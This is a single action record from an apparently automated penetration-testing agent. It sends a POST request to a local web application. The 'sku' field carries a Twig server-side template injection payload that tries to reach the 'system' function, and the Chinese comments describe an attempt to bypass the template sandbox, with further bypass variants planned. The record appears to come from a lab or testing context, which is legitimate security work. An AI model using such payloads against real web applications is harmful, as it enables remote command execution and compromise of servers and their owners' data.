# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试Twig _self.env属性链与raw filter绕过沙箱转义

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含命令执行结果或Twig报错差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku={{_self.env.getFunction('system').callable|default('none')}}\u0026name=ssti_self_env_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"测试Twig _self.env属性链与raw filter绕过沙箱转义","identifier":"twig_sandbox_self_env_test","next_movements":[{"id":"twig_sandbox_bypass_variants","op":"doing"}]}
```

